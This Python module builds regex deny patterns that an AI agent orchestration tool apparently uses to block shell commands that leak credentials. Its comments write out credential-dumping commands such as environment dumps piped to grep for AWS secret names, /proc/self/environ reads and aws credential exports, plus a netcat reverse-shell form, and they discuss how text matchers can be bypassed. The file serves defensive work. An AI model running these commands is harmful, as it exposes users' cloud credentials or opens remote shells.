"""The regex text the built-in denied-command rows are built from.

One word list says which AWS variable names are secret-bearing, so the grep,
awk/sed and printenv rows agree on it. The verbs and command shapes those rows
look for, and the patterns made of them, follow, each beside the reasoning for
its shape.

:mod:`kiro_crew.security.denied_rules_catalog` imports every name its rows use,
and :mod:`kiro_crew.security.denied_rules` is the import path callers read them by.
"""

from __future__ import annotations

# Variable-name words that make an AWS variable secret-BEARING, i.e. printing it
# prints a credential. ``ACCESS`` counts: ``AWS_ACCESS_KEY_ID`` is half of a key
# pair and is the name an exfiltrator selects for first.
_AWS_SECRET_WORDS: tuple[str, ...] = ("SECRET", "SESSION", "SECURITY", "ACCESS")
_AWS_SECRET_VAR_NAMES = r"(?:" + "|".join(_AWS_SECRET_WORDS) + r")"


def _aws_secret_word_prefix_alternation() -> str:
    """Alternation over every PROPER prefix of an :data:`_AWS_SECRET_WORDS` entry.

    ``grep`` selects by SUBSTRING, so ``env | grep AWS_S`` prints
    ``AWS_SECRET_ACCESS_KEY``'s value exactly as ``env | grep AWS_SECRET`` does. A
    selector that only recognised whole words would therefore treat a one-keystroke
    truncation as benign. Matching a truncation is only sound where the operand ENDS
    there, though -- ``AWS_SDK_LOAD_CONFIG`` also begins ``AWS_S`` and leads nowhere
    secret -- which is why the caller pairs this alternation with a boundary
    lookahead and keeps the whole-word alternative separate (a whole word may be
    followed by more name characters, a truncation may not).

    Longest prefix first so the engine settles on the longest match without
    backtracking through the shorter ones.
    """
    prefixes = {word[:i] for word in _AWS_SECRET_WORDS for i in range(1, len(word))}
    return "|".join(sorted(prefixes, key=lambda prefix: (-len(prefix), prefix)))


# The name a text filter selects on, when selecting it can print a credential:
# the bare ``AWS`` / ``AWS_`` prefix (which selects every AWS variable, secrets
# included), a secret-bearing word, or a truncation of one that ends the operand.
# Selecting a named non-secret variable (``AWS_REGION``, ``AWS_PROFILE``,
# ``AWS_SDK_LOAD_CONFIG``) is allowed -- it cannot print a secret.
#
# The boundary classes include DIGITS: ``env | grep AWS1`` selects a variable whose
# name contains ``AWS1``, which no secret-bearing name does, so treating a digit as
# the end of the bare prefix would deny a command that cannot leak.
_AWS_SECRET_WORD_PREFIXES = _aws_secret_word_prefix_alternation()
_AWS_VAR_SELECTOR = (
    r"AWS(?:(?![A-Za-z0-9_])"
    r"|_(?![A-Za-z0-9])"
    rf"|_{_AWS_SECRET_VAR_NAMES}"
    rf"|_(?:{_AWS_SECRET_WORD_PREFIXES})(?![A-Za-z0-9_]))"
)
# grep reads its operand as a plain regex, so ``AWS-`` before a name character is
# a literal, which no secret-bearing name or credential value contains
# (``aws-account-id=``); its selector lets that shape pass, while any other hyphen
# can take a quantifier (``AWS-?``) and still ends the prefix. Only grep gets this.
# Where grep ignores that text instead (a PCRE comment, an optional group, a
# bracket), the rest of the pattern is judged as main judges it with a plain word.
# awk EVALUATES ``AWS-x`` as code on the variable ``AWS``, and sed lets ANY
# character delimit a regex address or an ``s`` command (``\-AWS-p`` is the regex
# ``AWS``), so a ``-`` in sed text cannot be read as a literal; both keep the
# boundary above.
_AWS_TEXT_VAR_SELECTOR = _AWS_VAR_SELECTOR.replace(
    r"AWS(?:(?![A-Za-z0-9_])", r"AWS(?:(?![A-Za-z0-9_]|-[A-Za-z0-9_])", 1
)

# Spellings that DUMP the environment. ``environ`` is one because
# ``/proc/<pid>/environ`` IS the process environment under a path, and ``typeset``
# because with no operand it prints every variable WITH its value. Both are here
# explicitly rather than by accident: a substring matcher caught them only because
# ``environ`` contains ``env`` and ``typeset`` contains ``set``, so bounding the
# verb as a word -- which is what stops ``pyenv``, ``dotenv``, ``src/environment``
# and ``settings.py`` from counting -- would otherwise DROP two real dumps.
# Longest spelling first so the alternation settles on ``environ`` rather than on
# the ``env`` prefix inside it.
_ENV_DUMP_VERBS = r"(?:environ|printenv|typeset|export\s+-p|env|set)"

# Where one command ends and the next can begin, as a character class body: a
# newline, ``;``, ``&`` (``&&`` and a background ``&``), ``|`` (``||``, ``|&``),
# ``(`` (a sub-shell, ``$(``, ``<(``), a backquote and ``{`` (a group, ``${ cmd;}``).
# Quote-unaware on purpose, like ``_CMD_SPLIT_RE``: one of these inside a quoted
# argument starts a segment too, which can only add a refusal, never remove one.
_COMMAND_BREAKS = r"\n;&|(`{"

# ``grep``, ``egrep`` or ``fgrep`` as the first word of a segment. These three have no
# flag that runs a helper (``rg --pre`` and ``ack --pager`` do, which is why the
# search-operand exception in ``denied_rules`` trusts the same three and no others).
# Leading whitespace stays in this segment: a newline starts a separate scan.
_GREP_HEAD = r"[^\S\n]*[ef]?grep(?=\s)"

# Where a segment starts: the start of the text, or a command break. kiro-cli titles
# a shell call ``Running: <command>`` and the deny tiers judge that title as a
# subject of its own, so ONE exact leading ``running: `` is read through, as
# ``denied_rules._exception_applies`` does: the title gets the verdict of the command
# it displays. The two start-of-text branches exclude each other, so a rule cannot
# back out of the prefix and read the title as a command that grep does not head.
_SEGMENT_START = rf"(?:^(?!running: )|^running: |[{_COMMAND_BREAKS}])"

# Text in COMMAND POSITION: anywhere in a segment that grep does not head. The rule
# built on it needs its first word to RUN (an interpreter), and grep runs none of its
# words, so a search FOR those words is text.
#
# This is deliberately not "the first word of a segment". A wrapper can be any word
# (``sudo``, ``command``, ``exec``, ``nohup``, ``time``, ``xargs``, ``uv run``,
# ``timeout 5``, ``aws-vault exec p --``), and so can a prefix (``then``, ``do``,
# ``!``, ``X=1``), so an anchor that lists them fails OPEN on the next one; a
# repeated ``X=1`` group is also a shape ``is_safe_user_regex`` refuses to publish.
# Naming the one head that is known not to run its words fails CLOSED instead.
_COMMAND_POSITION = rf"{_SEGMENT_START}(?!{_GREP_HEAD})[^{_COMMAND_BREAKS}]*?"

# grep's options and its SEARCH PATTERN: the head, every leading word that begins
# with ``-``, then the first word that does not (one quoted string counts as one
# word). grep prints neither: that word is the pattern, or the pattern file of a
# ``-f`` before it. A redirect ends the word, so ``grep ''</proc/self/environ`` does
# not hide the file in it, and a bare ``--`` is not read as an option, because the
# word after it is the pattern whatever it begins with. Each part can match one way
# only, so a rule cannot back out of it to read the same text as something else.
#
# No part crosses a command break, quoted or not (the blank before the pattern word
# is any whitespace but a newline, which is a break). The matcher keeps the FIRST match
# of a rule's opening fragment and searches for the rest after it, so a pattern word
# that ran on over a ``|`` would carry the opening past the very pipe the dump rules
# look for next (``grep q|env|grep -e AWS_SECRET -e set``). A quoted pattern that
# holds a break is therefore not skipped at all, which costs nothing: the break
# inside it already starts a segment of its own.
_GREP_SEARCH_WORDS = (
    _GREP_HEAD
    + rf"(?:(?!\s[^\s-]|\s--\s)[^{_COMMAND_BREAKS}])*"
    + rf"[^\S\n](?:'[^'{_COMMAND_BREAKS}]*'|\"[^\"{_COMMAND_BREAKS}]*\"|[^\s'\"<>{_COMMAND_BREAKS}-])"
    + rf"[^\s<>{_COMMAND_BREAKS}]*(?=[\s<>{_COMMAND_BREAKS}]|$)"
)

# Text that can DUMP: as ``_COMMAND_POSITION``, except that in a segment grep heads
# only its options and search pattern are skipped. grep opens the files it is given,
# and ``/proc/<pid>/environ`` is one, so a dump verb after the search pattern still
# counts (``grep -a '' /proc/self/environ | grep AWS_S``). A grep segment whose words
# cannot be read this way is not skipped at all.
_DUMP_POSITION = (
    _SEGMENT_START + rf"(?:{_GREP_SEARCH_WORDS}|(?!{_GREP_SEARCH_WORDS}))"
    rf"[^{_COMMAND_BREAKS}]*?"
)

# The same text gives grep, egrep or fgrep another meaning: a shell function, an
# alias or a ``hash -p`` entry of that name. ``grep(){ "$@"; }; grep env | ...``
# runs ``env``, so after such a line the head word proves nothing. The narrowed
# rules count the redefinition itself as their first word: they answer as they did
# before the narrowing whenever a dump verb or an interpreter follows, and the cost
# is that a text which redefines grep and then pipes anything to an AWS filter is
# refused. Only a redefinition spelled plainly is seen. The run before the name is
# bounded so a long line of ``alias`` words is not rescanned from each one.
#
# An alias whose value is one plain grep invocation (``alias grep='grep --color=auto'``,
# ``alias grep="grep -n"``, ``alias grep=grep``) gives grep no other meaning and does
# not count. A value that holds a command break, a ``$`` or a backslash, or runs on
# past its closing quote, is not plain.
_GREP_ALIAS_PLAIN = (
    rf"(?:'[ef]?grep(?:[^\S\n][^'{_COMMAND_BREAKS}]*)?'"
    rf"|\"[ef]?grep(?:[^\S\n][^\"$\\{_COMMAND_BREAKS}]*)?\""
    r"|[ef]?grep)"
    rf"(?![^\s{_COMMAND_BREAKS}])"
)
_GREP_REBOUND = (
    r"(?:(?<![\w.-])[ef]?grep\s*\(\s*\)"
    r"|(?<![\w-])function\s+[ef]?grep(?![\w-])"
    rf"|(?<![\w-])alias\s[^{_COMMAND_BREAKS}]{{0,200}}?(?<![\w./-])[ef]?grep="
    rf"(?!{_GREP_ALIAS_PLAIN})"
    rf"|(?<![\w-])hash\s[^{_COMMAND_BREAKS}]{{0,200}}?(?<![\w./-])[ef]?grep(?![\w-]))"
)

# An environment dump PIPED through a text filter that selects AWS variables.
# Backs the disableable ``credential-exfil-env-grep-aws`` rule, which the always-on
# keystone re-enforces by id (``_ENV_CRED_SHARED_RULE_IDS``) so the two tiers cannot
# drift apart.
#
# The narrowing this rule carries over a plain substring match is entirely in its
# two anchors, because those are the two an attacker cannot rewrite around:
# * the dump verb must both BEGIN and END a word (``(?<![\w-])`` / ``(?!\w)``), so
#   ``unset``, ``offset``, ``pyenv``, ``dotenv``, ``virtualenv``,
#   ``src/environment`` and ``settings.py`` are not dumps. A ``.`` or ``/`` before
#   the verb is deliberately allowed: ``/usr/bin/env``, ``/bin/printenv`` and
#   ``/proc/self/environ`` are the same dumps under a path and are the most
#   ordinary spelling of the command. The filter word is bounded on BOTH sides, so
#   ``'grep'`` and ``/usr/bin/grep`` count while ``grepfoo`` and the ``sed`` in ``used``
#   do not; the prefixed spellings (``egrep``, ``gawk``, ``gsed``) are listed for it;
# * the selector must be a name whose selection can PRINT a credential
#   (``_AWS_VAR_SELECTOR``) -- ``env | grep AWS_REGION`` cannot, and is allowed.
# A ``|`` must appear between the dump and the filter, which is what keeps ``env``
# as a wrapper (``env FOO=1 cmd``), ``set -e; grep AWS_ file.txt`` and
# ``cat .env; grep AWS_ config.py`` out.
# * the dump verb must not be a word grep SEARCHES FOR (``_DUMP_POSITION``):
#   ``git log | grep -i 'env' | grep AWS`` and ``grep -n set f | sed -n '/AWS_SECRET/p'``
#   read text and dump nothing. Every other position still counts, wrappers
#   included, and so does a file grep is handed after its pattern.
#
# The gaps are deliberately plain ``.*`` -- ordered existence across the text (the
# matcher crosses line breaks), with no statement or pipeline-stage scoping.
# A statement-scoped span has to treat ``;`` and ``&`` as separators, and a regex
# cannot tell a separator from the identical character inside a quoted argument:
# ``env | sed 's/;/x/' | grep AWS_SECRET_ACCESS_KEY`` and
# ``env | grep -E 'a&b|AWS_SECRET'`` are ordinary credential dumps whose only
# unusual feature is a quoted separator, and a span that stops there fails OPEN.
# Guessing the other way costs an over-block instead: a ``set …`` earlier in the
# text makes any later ``… | grep AWS_`` a match. That is the
# residual, it is the safe direction, and it is the reason the gaps are not spans.
#
# What this rule does NOT cover, on purpose: a dump REDIRECTED to a file and read
# back with no pipe (``env > f; grep AWS_SECRET f``). Correlating the sink with the
# reader needs a backreference, which the RE2-style engine these built-ins are
# authored for does not have; and blocking only the ``grep`` spelling would be no
# control at all, since ``awk``, ``sed`` and a plain ``cat`` of the same file read
# it just as well and are equally unmatched. The output layer's
# ``redact_credentials`` (AKIA/ASIA plus high-entropy detection) is what stands
# between that shape and a chat surface.
_ENV_DUMP_START = rf"(?:{_DUMP_POSITION}(?<![\w-]){_ENV_DUMP_VERBS}(?!\w)|{_GREP_REBOUND})"
_ENV_DUMP_GREP_AWS_PATTERN = (
    _ENV_DUMP_START
    + r".*\|.*"
    + r"(?<![\w-])[a-z0-9]{0,5}grep(?!\w)"
    + r".*"
    + _AWS_TEXT_VAR_SELECTOR
)
_ENV_DUMP_AWK_SED_AWS_PATTERN = (
    _ENV_DUMP_START
    + r".*\|.*"
    + r"(?<![\w-])(?:[gmn]?awk|g?sed|ssed)(?!\w)"
    + r".*"
    + _AWS_VAR_SELECTOR
)

# ``printenv NAME...`` prints the named variables' VALUES, so naming a
# secret-bearing variable is a credential read. Naming a non-secret one
# (``printenv AWS_REGION``) is not. Unlike ``grep``, ``printenv`` takes EXACT
# names, so a truncation (``printenv AWS_S``) prints nothing and is not denied --
# which is why this pattern uses the whole-word alternation and the piped form
# (``printenv | grep ...``) is ``_ENV_DUMP_GREP_AWS_PATTERN``'s job.
_PRINTENV_AWS_SECRET_PATTERN = r"(?<![\w-])printenv(?!\w).*AWS_" + _AWS_SECRET_VAR_NAMES

# A Python interpreter in command position, then the SDK's credentials module.
# The interpreter word may carry a prefix or a version (``ipython``, ``python3.12``,
# ``/usr/bin/python3``) but must END as a command word does. ``/`` after it makes it
# a folder (``python3.12/site-packages/botocore/credentials.py``, which a ``grep`` or
# ``wc`` of the SDK's source names), ``=`` makes it a variable (``PYTHONPATH=``), and
# a rule id (``...-python-botocore-credentials``) is one word with no interpreter in it.
# A redefinition of grep counts as the first word too (``_GREP_REBOUND``), as a
# branch of its own. It must not sit inside the command-position branch: its span
# runs from ``alias`` or ``hash`` to a later ``grep``, so a decoy ``hash`` before a
# real interpreter word would carry the opening past the payload
# (``env -u hash python3 -c 'import botocore.credentials ... as grep'``).
#
# One gap between the matcher and this regex is left, and it holds no payload. The
# matcher keeps the FIRST match of the opening. In one segment that holds a
# redefinition, then ``botocore``, then an interpreter word, that first match is
# the interpreter word, so the matcher finds no ``botocore`` after it while the
# whole regex would back up to the redefinition. Nothing in such a segment runs:
# its words are the arguments of ``alias`` or ``hash``.
# Start at the word's left bound and stop its prefix at the first ``python``.
# Each word then has one candidate interpreter, even if it repeats that literal;
# a rejected folder or assignment cannot retry overlapping suffixes of the word.
_PYTHON_BOTOCORE_CREDENTIALS_PATTERN = (
    rf"(?:{_COMMAND_POSITION}(?<![\w.-])(?:(?!python)[\w.-])*"
    rf"python[\w.-]*(?![\w./=-])|{_GREP_REBOUND})" + r".*botocore.*credentials"
)

# The option run every ``aws <service> <verb>`` row in this catalog uses, spelled the
# same so ``denied_rules._linearize_deny_pattern`` rewrites it to its linear form.
_CLI_FLAG_RUN = r"(?:\s+--?[a-z-]+(?:[= ]\S+)?)*"

# Commands whose OUTPUT is a credential. Speed bumps, not a fence: each refuses the
# plain command, and a script, another spelling or the file tools can still reach the
# same bytes. Their program word must be the FIRST WORD of a command, so that a
# search, a commit message or a config line that only mentions the words is not
# refused: a false refusal costs more here than a missed spelling.
#
# The first word of a command: a segment start, blanks, at most one wrapper word, at
# most three ``NAME=value`` prefixes, then an optional path (``/usr/local/bin/aws``).
# Each prefix is its own optional group, written out rather than repeated, because
# ``is_safe_user_regex`` refuses a repeated group that holds a quantifier. No part
# crosses a newline or another command break, so each segment is read once. Any other
# wrapper (``timeout 5``, ``aws-vault exec p --``, ``bash -c '…'``) is not reached.
_COMMAND_START = (
    _SEGMENT_START
    + r"[^\S\n]*"
    + r"(?:(?:sudo|command|exec|env|nohup|time)[^\S\n]+)?"
    + rf"(?:\w+=[^\s{_COMMAND_BREAKS}]*[^\S\n]+)?" * 3
    + rf"(?:[^\s'\"<>={_COMMAND_BREAKS}]*/)?"
)
# What may follow the last word of such a command: blanks, then the end of the text,
# a command break, a redirect, ``)`` or an option. None of the three programs takes a
# bare operand there (a redirect may name its descriptor, ``2>``), so a quote (``'x|ada credentials print'``) or a bare word (the
# gate's quote-stripped view of that segment, ``ada credentials print docs/``) means
# the text only mentions the command. The blank run sits in a look-ahead and stops at
# a newline, so it is read once per candidate.
_WORD_END = rf"(?=[^\S\n]*(?:$|\d*[<>]|[){_COMMAND_BREAKS}])|[^\S\n]+-)"
_AWS_CONFIGURE = _COMMAND_START + r"aws" + _CLI_FLAG_RUN + r"\s+configure" + _CLI_FLAG_RUN
_AWS_EXPORT_CREDENTIALS_PATTERN = _AWS_CONFIGURE + r"\s+export-credentials" + _WORD_END
# ``get`` of a key that holds a secret or a token, bare or dotted
# (``profile.dev.aws_session_token``), as one whole word, bare or quoted. ``region``,
# ``aws_access_key_id``, ``sso_session`` and ``web_identity_token_file`` name no
# secret and are not matches, and neither is the value of ``--profile``
# (``--profile secrets-prod region``). The look-ahead finds the secret word once per
# key, so a long key is read in one pass.
_AWS_SECRET_KEY = r"(?=[\w.]*(?:secret|session_token|security_token))[\w.]+"
_AWS_CONFIGURE_GET_SECRET_PATTERN = (
    _AWS_CONFIGURE
    + r"\s+get"
    + _CLI_FLAG_RUN
    + r"\s+(?<!--profile\s)"
    + rf"(?:'{_AWS_SECRET_KEY}'|\"{_AWS_SECRET_KEY}\"|{_AWS_SECRET_KEY})"
    + _WORD_END
)
_ADA_CREDENTIALS_PRINT_PATTERN = (
    _COMMAND_START
    + r"ada"
    + _CLI_FLAG_RUN
    + r"\s+credentials"
    + _CLI_FLAG_RUN
    + r"\s+print"
    + _WORD_END
)
# A file printer or copier handed the file ``AWS_SHARED_CREDENTIALS_FILE`` names, as
# its first operand and in the variable's shell spelling. The literal path is not
# matched: no row here matches a path (see the note below).
_PRINT_SHARED_CREDENTIALS_FILE_PATTERN = (
    _COMMAND_START
    + r"(?:cat|tac|nl|head|tail|less|more|strings|base64|xxd|od|cp)"
    + _CLI_FLAG_RUN
    + r"\s+['\"]?\$\{?AWS_SHARED_CREDENTIALS_FILE(?!\w)"
)

# netcat with a program to execute -- ``nc -e /bin/sh host port`` -- with ``nc``
# required to BEGIN a token. ``rsync -e ssh`` ENDS in exactly the letters
# ``nc -e``, so an unanchored substring refuses every rsync with a detached
# remote-shell flag (the ordinary rsync-over-ssh transfer), and every read-only
# command that merely quotes that phrase, as a reverse shell. The left boundary
# is two fixed-width lookbehinds. The first excludes a word character, ``.``
# or ``-`` directly before the verb (``rsync``, ``vnc``, ``dataset.nc``, a
# ``-nc`` flag). The second excludes the ``\w=`` assignment shape -- a word
# character then ``=`` -- directly before the verb (``X=nc``); a ``=`` alone at
# the start of a word is not excluded (``=nc``), and neither is ``:`` (the
# drive-relative ``C:nc``). ``/``
# (``/usr/bin/nc``, ``./nc``), ``\`` (an alias-bypass ``\nc``), whitespace
# (``sudo nc``, ``env X=1 nc``, ``busybox nc``), a separator (``;`` ``&&`` ``||``
# ``|``) or an opener (``(``, ``$(``, a backtick, a quote) leaves the command token
# whole, so every genuine invocation the bare substring refuses is refused here
# too. ``\s+`` rather than one space is how the always-on exfil gate spells the
# same command (``exfil._BASH_EXFIL_RES``); the whitespace-normalized pass-2 view
# matches the padded form either way. Nothing constrains what follows the flag:
# getopt accepts the program glued to it (``-e/bin/sh``, ``-esh``), so the row
# fires on ``-e`` followed by anything. ``ncat`` is the sibling row's spelling and
# deliberately not this one's -- each row governs exactly its own spelling so an
# operator's toggle means what it says, and ``ncat`` has an ``a`` where this row's
# whitespace is, so the two cannot both fire on one spelling.
_NETCAT_EXEC_PATTERN = r"(?<![\w.-])(?<!\w=)nc\s+-e"

# ``AWS_CONFIG_FILE`` / ``AWS_SHARED_CREDENTIALS_FILE`` hold a PATH, not a
# secret, so the global secret scrub leaves both in an agent child's environment (the AWS CLI
# and SDKs read them); ``acp.client._apply_pod_home_remap`` drops both for a pod child.
#
# Two general rules are deliberately ABSENT here, and the reasoning is worth keeping
# because it generalizes to any future "deny the variable name" proposal: a
# shell dereference (``$NAME``, ``${NAME}``, ``%NAME%``, ``!NAME!``,
# ``$env:NAME``) and an inline-interpreter environment lookup
# (``os.environ['NAME']``).
#
# One narrow row does exist: ``credential-exfil-print-shared-credentials-file``
# refuses a plain file printer handed ``$AWS_SHARED_CREDENTIALS_FILE``
# (docs/request-for-change/rfc-aws-owner-granted-access.md, M10). It answers the
# objection below by what it claims, not by what it covers: its description and
# security.md call it a speed bump for the plain command and name the literal path,
# a substitution and a script as not matched. It is not a fence and the reasoning
# below still rules out growing it into one.
#
# Such a rule is only reachable at all when something EXPORTS one of these
# names into an agent child pinned at the real home, which would make the name
# an alias for a path the sensitive-path keystone fences; because the matchers
# here work on command TEXT with no variable expansion, that alias would be
# reachable while the literal path is refused.
#
# Closing that retrieval one spelling at a time -- the shell sigils, then the
# interpreter lookup, then ``cp "$(printenv NAME)" x`` -- is the shape of a
# losing race: command substitution, ``eval``, indirect expansion
# (``v=NAME; cat "${!v}"``), and a two-line helper script are all still
# available, and no text matcher can see through them. The alias is denied at
# its source instead: the remap in ``acp.client._apply_pod_home_remap`` exports
# neither name. With nothing manufacturing the alias, such rules would guard
# only an operator who set the variable in their own environment -- their own
# named file, not an alias this codebase created -- at the cost of implying a
# completeness the pattern class cannot deliver. Partial coverage of an
# unbounded bypass space is worse than none, because it reads as a fence.
#
# That judgement holds across this whole catalog, so this note reads as
# precedent rather than as an exception: the twenty-seven
# sensitive-file-read rows are absent for the identical reason, so no path --
# named literally or through a variable -- is fenced at the text layer. The
# floor is
# ``redact_credentials`` on the output, ``is_sensitive_path`` on every resolved
# path a file tool opens (which anchors ``KIROCREW_OS_HOME`` as an alternate home
# root, so a pod's relocated credential tree is covered there), and the OS sandbox
# on the subprocess. ``_AWS_SECRET_VAR_NAMES`` above still denies retrieval of the
# variables that hold a SECRET rather than a path; that set is closed and
# enumerable, which is why a name-based rule is defensible there and not here.
